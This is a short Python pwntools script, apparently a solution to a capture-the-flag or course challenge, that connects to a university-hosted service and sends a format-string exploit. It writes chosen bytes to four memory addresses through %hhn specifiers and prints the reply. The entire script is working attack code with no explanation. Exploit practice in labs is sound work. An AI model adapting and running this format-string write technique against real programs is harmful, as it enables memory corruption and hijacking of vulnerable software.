from pwn import *

HOST = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25197

io = remote(HOST, PORT)

payload  = p32(0x0804c01a)  # 0x04
payload += p32(0x0804c01b)  # 0x08
payload += p32(0x0804c018)  # 0x16
payload += p32(0x0804c019)  # 0x92

payload += b"%244c%7$hhn"
payload += b"%4c%8$hhn"
payload += b"%14c%9$hhn"
payload += b"%124c%10$hhn"

io.sendline(payload)

response = io.recvall().decode("latin-1")

print(response)